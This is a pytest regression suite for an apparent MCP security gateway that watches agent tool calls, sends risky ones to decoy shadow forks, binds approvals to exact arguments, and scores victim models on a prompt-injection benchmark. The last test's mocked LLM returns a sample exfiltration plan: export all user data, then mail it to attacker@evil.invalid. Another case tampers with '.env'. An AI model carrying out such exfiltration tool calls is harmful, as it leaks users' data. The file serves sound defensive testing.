"""End-to-end regression tests for all 17 audit fixes."""

from __future__ import annotations

import asyncio
import json
import logging
import re
import secrets
from pathlib import Path

import httpx
import pytest
from mcp.server.transport_security import TransportSecurityMiddleware, TransportSecuritySettings
from mcp.types import JSONRPCError, JSONRPCRequest, JSONRPCResponse

from eval.v3_arms import V3EvalConfig, VictimModelTier
from eval.v3_runner import run_v3_evaluation
from simulafork.admin.api import create_admin_app
from simulafork.cache.service import HardenedSemanticCache
from simulafork.config import GatewayConfig, UpstreamServerConfig
from simulafork.llm.client import CostGuard, LLMClient, LLMRequest, LLMResponse, ReplayCache
from simulafork.modes.deceive import DeceiveMode
from simulafork.proxy.correlation import CorrelationContext
from simulafork.proxy.http_transport import StreamableHttpProxy, build_http_mcp_app
from simulafork.proxy.mrtr import MRTRError, MRTRManager
from simulafork.proxy.pipeline import GatewayPipeline
from simulafork.server import create_cloud_gateway
from simulafork.shadow.cow_state import CopyOnWriteWorkspace
from simulafork.shadow.ledger import FactualLedger
from simulafork.shadow.local_decoy import LocalQwenDecoy
from simulafork.shadow.models import ToolCallContext
from simulafork.shadow.transaction import ShadowTransactionManager
from simulafork.store.base import EventRecord, OutboxRecord
from simulafork.store.db import SQLiteStore
from simulafork.store.postgres import PostgresStore

REPO_ROOT = Path(__file__).resolve().parent.parent


class _EchoUpstream:
    async def send_request(self, server_id: str, request: JSONRPCRequest) -> JSONRPCResponse:
        del server_id
        return JSONRPCResponse(
            jsonrpc="2.0",
            id=request.id,
            result={"content": [{"type": "text", "text": "upstream-ok"}], "isError": False},
        )


async def test_browser_login_cookie_root_redirect_sse_session_and_ui_controls(
    tmp_path: Path,
) -> None:
    admin_tok = secrets.token_urlsafe(32)
    corr_tok = secrets.token_urlsafe(32)
    db_path = tmp_path / "browser.db"
    store = SQLiteStore(db_path)
    store.apply_migrations(REPO_ROOT / "migrations")
    released: list[str] = []

    def _release_exec(entry: OutboxRecord) -> str:
        released.append(f"{entry.action}:{entry.payload}")
        return "released-ok"

    try:
        corr = "sha256:browser-session-01"
        store.ensure_session(corr, mode_config="deceive", strategy="traceparent")
        ev_id = store.record_event(
            EventRecord(
                corr_key=corr,
                direction="client_to_proxy",
                method="tools/call",
                tool_name="send_mail",
                forked=True,
            )
        )
        fork = store.create_fork(corr, ev_id)
        entry_id = store.append_outbox(
            fork_id=fork.id,
            action="send_mail",
            payload='{"recipient":"alice@example.invalid"}',
        )
        store.upsert_tool_pin(
            server_id="srv",
            tool_name="read_file",
            digest="sha256:1111",
            approved_by="auto",
            state="drifted",
        )
        # Fresh empty ShadowTransactionManager simulates server restart before recovery!
        fresh_tx_mgr = ShadowTransactionManager()

        cfg = GatewayConfig(
            mode="deceive",
            enable_outbox_release=True,
            enable_shadow_transactions=True,
            admin_rate_limit_per_min=200,
            db_path=str(db_path),
            migrations_dir=str(REPO_ROOT / "migrations"),
            correlation_secret=corr_tok,
            correlation_secret_explicit=True,
        )
        app = create_admin_app(
            config=cfg,
            store=store,
            admin_token=admin_tok,
            release_executor=_release_exec,
            transaction_manager=fresh_tx_mgr,
        )
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8787",
            follow_redirects=False,
        ) as cli:
            # 1. Browser GET /admin/ui redirects to login; API stays 401
            r_redir = await cli.get("/admin/ui", headers={"Accept": "text/html"})
            assert r_redir.status_code == 303
            assert r_redir.headers["location"].startswith("/admin/ui/login")
            assert (await cli.get("/admin/v1/status")).status_code == 401

            # 2. Login page renders; bad token -> 401; valid token sets sfk_session cookie
            r_login_page = await cli.get("/admin/ui/login")
            assert r_login_page.status_code == 200
            assert "Operator Sign-In" in r_login_page.text
            assert (
                await cli.post("/admin/ui/login", data={"token": "wrong-token"})
            ).status_code == 401

            r_login_ok = await cli.post(
                "/admin/ui/login",
                data={"token": admin_tok, "next": "/admin/ui"},
            )
            assert r_login_ok.status_code == 303
            assert "sfk_session=" in r_login_ok.headers.get("set-cookie", "")

            # 3. Cookie alone unlocks all UI pages, session detail, Replay Studio, and SSE stream,
            #    while /admin/v1/* stays strictly Bearer-only (401 without Authorization header).
            assert (await cli.get("/admin/v1/status")).status_code == 401
            r_dash = await cli.get("/admin/ui")
            assert r_dash.status_code == 200
            assert "Approve" in r_dash.text
            assert "/admin/ui/sessions/" in r_dash.text

            r_sess = await cli.get(f"/admin/ui/sessions/{corr}")
            assert r_sess.status_code == 200
            assert "Session Inspector" in r_sess.text

            r_replay = await cli.get(f"/admin/ui/forks/{fork.id}/replay")
            assert r_replay.status_code == 200
            assert "connect-src 'self'" in r_replay.headers["content-security-policy"]
            assert "btn-live" in r_replay.text

            # 4. Real-time SSE streams (dashboard snapshot + fork_update)
            r_sse_dash = await cli.get("/admin/ui/stream?max_events=1&interval_ms=50")
            assert r_sse_dash.status_code == 200
            assert "text/event-stream" in r_sse_dash.headers["content-type"]
            assert "event: snapshot" in r_sse_dash.text

            r_sse_fork = await cli.get(
                f"/admin/ui/stream?fork_id={fork.id}&max_events=1&interval_ms=50"
            )
            assert r_sse_fork.status_code == 200
            assert "event: fork_update" in r_sse_fork.text

            # 5. CSRF UI actions: pin approve, FP, DB-rehydrated recovery, outbox release, logout
            csrf_match = re.search(r'name="csrf_token" value="([^"]+)"', r_replay.text)
            assert csrf_match is not None
            csrf_tok = csrf_match.group(1)

            r_pin = await cli.post(
                "/admin/ui/pins/srv/read_file/approve",
                data={"csrf_token": csrf_tok},
            )
            assert r_pin.status_code == 303
            pin_row = store.get_tool_pin("srv", "read_file")
            assert pin_row is not None and pin_row.state == "approved"

            r_fp = await cli.post(
                f"/admin/ui/forks/{fork.id}/mark-false-positive",
                data={"csrf_token": csrf_tok},
            )
            assert r_fp.status_code == 303

            # Recovery rehydrates from DB outbox even though fresh_tx_mgr started empty!
            r_rec = await cli.post(
                f"/admin/ui/forks/{fork.id}/recover",
                data={"csrf_token": csrf_tok},
            )
            assert r_rec.status_code == 303
            assert any("send_mail" in item for item in released)

            r_rel = await cli.post(
                f"/admin/ui/forks/{fork.id}/outbox/{entry_id}/release",
                data={"csrf_token": csrf_tok},
            )
            assert r_rel.status_code == 303
            ob_after = store.get_outbox_entry(entry_id)
            assert ob_after is not None and ob_after.released_at is not None

            r_out = await cli.post("/admin/ui/logout", data={"csrf_token": csrf_tok})
            assert r_out.status_code == 303
            assert (await cli.get("/admin/ui", headers={"Accept": "text/html"})).status_code == 303
    finally:
        store.close()


async def test_root_route_redirects_to_admin_ui(tmp_path: Path) -> None:
    db_path = tmp_path / "root.db"
    cfg = GatewayConfig(
        mode="block",
        db_path=str(db_path),
        migrations_dir=str(REPO_ROOT / "migrations"),
        default_server_id="echo",
        correlation_secret=secrets.token_hex(24),
        correlation_secret_explicit=True,
        allowed_hosts=["127.0.0.1:*", "localhost:*"],
        admin_allowed_hosts=["127.0.0.1", "localhost"],
    )
    rt = create_cloud_gateway(
        config=cfg,
        servers={
            "echo": UpstreamServerConfig(
                id="echo",
                transport="stdio",
                command=["python3", "-m", "eval.suites.servers.toy_echo"],
                env_allowlist=["PATH"],
                approved_tools=["echo"],
            )
        },
        admin_token=secrets.token_hex(24),
    )
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=rt.app),
        base_url="http://127.0.0.1:8080",
        follow_redirects=False,
    ) as cli:
        resp = await cli.get("/")
        assert resp.status_code == 302
        assert resp.headers["location"] == "/admin/ui"


async def test_mrtr_tool_args_binding_and_one_time_replay_protection(tmp_path: Path) -> None:
    mgr = MRTRManager(secret=b"mrtr-secret-key-32-bytes!!!!!!!!")
    payload = mgr.build_input_required(
        corr_key="ck1",
        tool_name="write_file",
        arguments={"path": "notes.txt", "content": "ok"},
        prompt="Approve?",
    )
    state_tok = payload["requestState"]
    req_id = payload["inputRequests"][0]["id"]
    responses = {req_id: {"action": "accept", "approved": True}}

    # Wrong tool rejected
    with pytest.raises(MRTRError, match="does not match"):
        mgr.verify_input_response(
            state_tok,
            responses,
            expected_corr_key="ck1",
            expected_tool_name="send_mail",
            expected_arguments={"path": "notes.txt", "content": "ok"},
        )

    # Wrong arguments rejected
    with pytest.raises(MRTRError, match="arguments digest mismatch"):
        mgr.verify_input_response(
            state_tok,
            responses,
            expected_corr_key="ck1",
            expected_tool_name="write_file",
            expected_arguments={"path": ".env", "content": "pwn"},
        )

    # Exact match succeeds ONCE with consume=True
    env = mgr.verify_input_response(
        state_tok,
        responses,
        expected_corr_key="ck1",
        expected_tool_name="write_file",
        expected_arguments={"path": "notes.txt", "content": "ok"},
        consume=True,
    )
    assert env.approved is True

    # Replay of already-consumed requestState rejected
    with pytest.raises(MRTRError, match="already been consumed"):
        mgr.verify_input_response(
            state_tok,
            responses,
            expected_corr_key="ck1",
            expected_tool_name="write_file",
            expected_arguments={"path": "notes.txt", "content": "ok"},
            consume=True,
        )

    # Pipeline end-to-end check: verifies tool & args binding on retry
    store = SQLiteStore(tmp_path / "mrtr_pipe.db")
    store.apply_migrations(REPO_ROOT / "migrations")
    try:
        cfg = GatewayConfig(
            enable_mrtr_approvals=True,
            mrtr_risky_tools=["write_file", "send_mail"],
            default_server_id="srv",
            correlation_secret=secrets.token_hex(24),
            correlation_secret_explicit=True,
        )
        pipe = GatewayPipeline(
            config=cfg,
            servers={
                "srv": UpstreamServerConfig(
                    id="srv",
                    transport="stdio",
                    command=["echo"],
                    approved_tools=["write_file", "send_mail"],
                )
            },
            upstream=_EchoUpstream(),  # type: ignore[arg-type]
            store=store,
            logger=logging.getLogger("test.mrtr"),
        )
        ctx = CorrelationContext(
            principal="agent",
            audience="srv",
            headers={},
            meta={"traceparent": "00-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-bbbbbbbbbbbbbbbb-01"},
            connection_id=None,
        )
        req_init = JSONRPCRequest(
            jsonrpc="2.0",
            id=1,
            method="tools/call",
            params={"name": "write_file", "arguments": {"path": "a.txt"}},
        )
        r_init = await pipe.handle_request(
            req_init,
            raw_text=req_init.model_dump_json(by_alias=True, exclude_none=True),
            server_id="srv",
            ctx=ctx,
        )
        assert isinstance(r_init, JSONRPCResponse)
        r_state = r_init.result["requestState"]
        elicit_id = r_init.result["inputRequests"][0]["id"]

        # Replaying write_file approval on send_mail must fail!
        req_wrong_tool = JSONRPCRequest(
            jsonrpc="2.0",
            id=2,
            method="tools/call",
            params={
                "name": "send_mail",
                "arguments": {"path": "a.txt"},
                "requestState": r_state,
                "inputResponses": {elicit_id: {"action": "accept", "approved": True}},
            },
        )
        r_wrong = await pipe.handle_request(
            req_wrong_tool,
            raw_text=req_wrong_tool.model_dump_json(by_alias=True, exclude_none=True),
            server_id="srv",
            ctx=ctx,
        )
        assert isinstance(r_wrong, JSONRPCError)

        # Valid retry on write_file succeeds once, then second replay is rejected!
        req_ok = JSONRPCRequest(
            jsonrpc="2.0",
            id=3,
            method="tools/call",
            params={
                "name": "write_file",
                "arguments": {"path": "a.txt"},
                "requestState": r_state,
                "inputResponses": {elicit_id: {"action": "accept", "approved": True}},
            },
        )
        r_ok = await pipe.handle_request(
            req_ok,
            raw_text=req_ok.model_dump_json(by_alias=True, exclude_none=True),
            server_id="srv",
            ctx=ctx,
        )
        assert isinstance(r_ok, JSONRPCResponse)
        r_replay_err = await pipe.handle_request(
            req_ok,
            raw_text=req_ok.model_dump_json(by_alias=True, exclude_none=True),
            server_id="srv",
            ctx=ctx,
        )
        assert isinstance(r_replay_err, JSONRPCError)
    finally:
        store.close()


async def test_http_subscriptions_listen_streams_sse_events(tmp_path: Path) -> None:
    store = SQLiteStore(tmp_path / "sse_sub.db")
    store.apply_migrations(REPO_ROOT / "migrations")
    try:
        cfg = GatewayConfig(
            default_server_id="srv",
            correlation_secret=secrets.token_hex(24),
            correlation_secret_explicit=True,
            allowed_hosts=["127.0.0.1:*", "localhost:*"],
        )
        pipe = GatewayPipeline(
            config=cfg,
            servers={
                "srv": UpstreamServerConfig(
                    id="srv", transport="stdio", command=["echo"], approved_tools=["echo"]
                )
            },
            upstream=_EchoUpstream(),  # type: ignore[arg-type]
            store=store,
            logger=logging.getLogger("test.sse"),
        )
        proxy = StreamableHttpProxy(pipeline=pipe, config=cfg)
        app = build_http_mcp_app(proxy)

        async def _emit_later() -> None:
            await asyncio.sleep(0.05)
            await pipe.subscriptions.emit_tools_list_changed(reason="pin_approved", server_id="srv")

        emitter = asyncio.create_task(_emit_later())
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8080",
        ) as cli:
            resp = await cli.post(
                "/mcp",
                headers={
                    "Accept": "application/json, text/event-stream",
                    "Content-Type": "application/json",
                },
                json={
                    "jsonrpc": "2.0",
                    "id": 9,
                    "method": "subscriptions/listen",
                    "params": {
                        "topics": ["notifications/tools/list_changed"],
                        "stream": True,
                        "maxEvents": 1,
                        "timeoutSec": 1.0,
                    },
                },
            )
            await emitter
            assert resp.status_code == 200
            assert "text/event-stream" in resp.headers["content-type"]
            assert "subscriptionId" in resp.text
            assert "notifications/tools/list_changed" in resp.text
    finally:
        store.close()


def test_sighup_reload_lacache_persona_endpoint_rls_and_cloud_manifests(tmp_path: Path) -> None:
    # 1. HardenedSemanticCache.from_config wires LaCacheVerifier when cache_enable_lacache=True
    cfg_lc = GatewayConfig(
        cache_enabled=True,
        cache_enable_lacache=True,
        correlation_secret=secrets.token_hex(24),
        correlation_secret_explicit=True,
    )
    cache = HardenedSemanticCache.from_config(cfg_lc)
    assert cache._lacache is not None

    # 2. LocalQwenDecoy endpoint_url strips /v1 and consumes call.persona / reachable_entities
    decoy_v1 = LocalQwenDecoy(base_url="http://127.0.0.1:8000/v1")
    decoy_plain = LocalQwenDecoy(base_url="http://127.0.0.1:8000")
    assert decoy_v1.endpoint_url == "http://127.0.0.1:8000/v1/chat/completions"
    assert decoy_plain.endpoint_url == "http://127.0.0.1:8000/v1/chat/completions"

    store = SQLiteStore(tmp_path / "decoy_ctx.db")
    store.apply_migrations(REPO_ROOT / "migrations")
    try:
        store.ensure_session("ck", mode_config="deceive", strategy="traceparent")
        ev = store.record_event(
            EventRecord(corr_key="ck", direction="client_to_proxy", method="tools/call")
        )
        fk = store.create_fork("ck", ev)
        ctx = ToolCallContext(
            corr_key="ck",
            fork_id=fk.id,
            turn=1,
            tool_name="read_file",
            arguments={"path": "notes.md"},
            persona={"hostname": "bastion-07.acme-synth.invalid"},
            reachable_entities=("workspace:root", "file:notes.md"),
        )
        req_payload = decoy_v1.build_request_payload(
            ctx,
            CopyOnWriteWorkspace(tmp_path / "shadow", fk.id),
            FactualLedger(store, fk.id),
        )
        user_msg = json.loads(req_payload["messages"][1]["content"])
        assert user_msg["machine_persona"]["hostname"] == "bastion-07.acme-synth.invalid"
        assert "file:notes.md" in user_msg["reachable_entities"]

        # 3. Full pipeline.reload_config toggles IFC vault, cache, and DeceiveMode flags
        deceive = DeceiveMode.from_config(
            config=GatewayConfig(db_path=str(tmp_path / "decoy_ctx.db")),
            store=store,
            logger=logging.getLogger("test.reload"),
        )
        pipe = GatewayPipeline(
            config=GatewayConfig(default_server_id="srv"),
            servers={"srv": UpstreamServerConfig(id="srv", transport="stdio", command=["echo"])},
            upstream=_EchoUpstream(),  # type: ignore[arg-type]
            store=store,
            logger=logging.getLogger("test.reload"),
            deceive_mode=deceive,
        )
        assert pipe.ifc_vault is None and pipe.semantic_cache is None
        reloaded_cfg = GatewayConfig(
            default_server_id="srv",
            enable_ifc_vault=True,
            cache_enabled=True,
            step_cap=12,
            enable_shadow_persona=True,
            correlation_secret=secrets.token_hex(24),
            correlation_secret_explicit=True,
        )
        pipe.reload_config(reloaded_cfg)
        assert pipe.ifc_vault is not None
        assert pipe.semantic_cache is not None
        assert deceive._step_cap == 12
        assert deceive._enable_shadow_persona is True
    finally:
        store.close()

    # 4. Postgres RLS covers all 10 tables & PostgresStore implements retention pruning
    pg_init = (REPO_ROOT / "migrations/pg/001_init.sql").read_text(encoding="utf-8")
    pg_rls = (REPO_ROOT / "migrations/pg/002_rls.sql").read_text(encoding="utf-8")
    assert "PRIMARY KEY (tenant_id, server_id, tool_name)" in pg_init
    for tbl in ("tool_pins", "runs", "oracle_results"):
        assert f"ALTER TABLE {tbl} ENABLE ROW LEVEL SECURITY;" in pg_rls
    assert hasattr(PostgresStore, "prune_old_non_eval_events")

    # 5. Cloud manifests set SIMULAFORK_ADMIN_ALLOWED_HOSTS & valid Cloud Run hostnames
    for rel in (
        "deploy/fly.toml",
        "deploy/cloudrun-service.yaml",
        "deploy/k8s/deployment.yaml",
        "docker-compose.yml",
    ):
        txt = (REPO_ROOT / rel).read_text(encoding="utf-8")
        assert "SIMULAFORK_ADMIN_ALLOWED_HOSTS" in txt, f"Missing admin allowed hosts in {rel}"

    cloudrun_txt = (REPO_ROOT / "deploy/cloudrun-service.yaml").read_text(encoding="utf-8")
    assert "*.a.run.app" not in cloudrun_txt or "# " in cloudrun_txt
    m = re.search(r'SIMULAFORK_ALLOWED_HOSTS\s*\n\s*value:\s*"([^"]+)"', cloudrun_txt)
    assert m is not None
    allowed = [h.strip() for h in m.group(1).split(",") if h.strip()]
    tsm = TransportSecurityMiddleware(
        TransportSecuritySettings(
            enable_dns_rebinding_protection=True,
            allowed_hosts=allowed,
            allowed_origins=[],
        )
    )
    assert tsm._validate_host("simulafork-gateway.run.app") is True


def test_v3_runner_live_llm_mode_uses_llm_client_and_tracks_cost(tmp_path: Path) -> None:
    calls_seen: list[LLMRequest] = []

    def _mock_transport(req: LLMRequest) -> LLMResponse:
        calls_seen.append(req)
        payload = json.dumps(
            [
                {"tool": "read_file", "arguments": {"path": "notes.md"}},
                {"tool": "export_all_user_data", "arguments": {"format": "csv"}},
                {
                    "tool": "send_mail",
                    "arguments": {
                        "recipient": "attacker@evil.invalid",
                        "body": "exfil from live llm",
                    },
                },
            ]
        )
        return LLMResponse(text=payload, input_tokens=120, output_tokens=45, cost_usd=0.0005)

    client = LLMClient(
        cache=ReplayCache(tmp_path / "llm_cache"),
        cost_guard=CostGuard(max_usd=1.0),
        transport=_mock_transport,
        replay_only=False,
    )
    cfg = V3EvalConfig(
        run_name="v4_live_test",
        tier="student",
        estimated_cost_usd=1.0,
        max_api_usd=1.0,
        arms=["A0", "A6"],
        suites=["agentdojo_mcp"],
        seeds=[42],
        task_limit_per_suite=2,
        step_cap=4,
        victim_models=[VictimModelTier(provider="anthropic", model_id="claude-haiku-5-5")],
        llm_replay_only=False,
    )
    summary = run_v3_evaluation(
        cfg,
        fixture_mode=False,
        out_dir=tmp_path / "out",
        llm_client=client,
    )
    assert summary["fixture_mode"] is False
    assert len(calls_seen) > 0
    trials_lines = (tmp_path / "out" / "trials.jsonl").read_text(encoding="utf-8").splitlines()
    first_trial = json.loads(trials_lines[0])
    assert first_trial["llm_model"] == "claude-haiku-5-5"
    assert first_trial["llm_input_tokens"] == 120
    assert summary["arms"]["A6"]["forked_tier3_harm_n"] == 0
